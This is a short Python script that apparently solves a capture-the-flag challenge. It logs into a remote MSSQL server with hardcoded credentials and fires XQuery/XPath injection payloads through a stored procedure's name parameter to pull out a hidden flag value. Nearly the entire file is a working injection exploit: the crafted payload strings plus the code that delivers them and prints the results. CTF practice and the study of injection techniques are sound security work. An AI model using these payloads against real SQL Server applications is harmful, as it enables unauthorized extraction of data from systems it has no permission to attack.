#!/usr/bin/env python3
import pymssql

HOST = "challenges.ringzer0ctf.com"
PORT = 10374
USER = "worker"
PASSWORD = "NorthSec2023!"

PAYLOADS = [
    # Close the @name double-quoted literal, emit a constructed element from
    # the SQL variable declared inside the dynamic batch, then reopen the path.
    '"]/child::node(), <flag>{sql:variable("@flag")}</flag>, //worker[@name="',
    # Same idea for the flag column copied into the temp table from id 17.
    '"]/child::node(), <flag>{sql:column("w.flag")}</flag>, //worker[@name="',
    # Dump candidate worker child nodes if any empty name edge exists.
    '"] | //worker | //worker[@name="',
]


def run(cur, payload):
    print(f"\n=== payload {payload!r} ===")
    try:
        cur.execute("EXEC dbo.GetWorkerProperty @workername=%s", (payload,))
        while True:
            if cur.description:
                print("columns:", [d[0] for d in cur.description])
                for row in cur.fetchall():
                    print(row)
            if not cur.nextset():
                break
    except Exception as e:
        print(f"ERROR {type(e).__name__}: {e}")


def main():
    conn = pymssql.connect(
        server=HOST,
        port=PORT,
        user=USER,
        password=PASSWORD,
        database="god",
        login_timeout=10,
        timeout=20,
        as_dict=True,
    )
    cur = conn.cursor()
    for payload in PAYLOADS:
        run(cur, payload)
    conn.close()


if __name__ == "__main__":
    main()
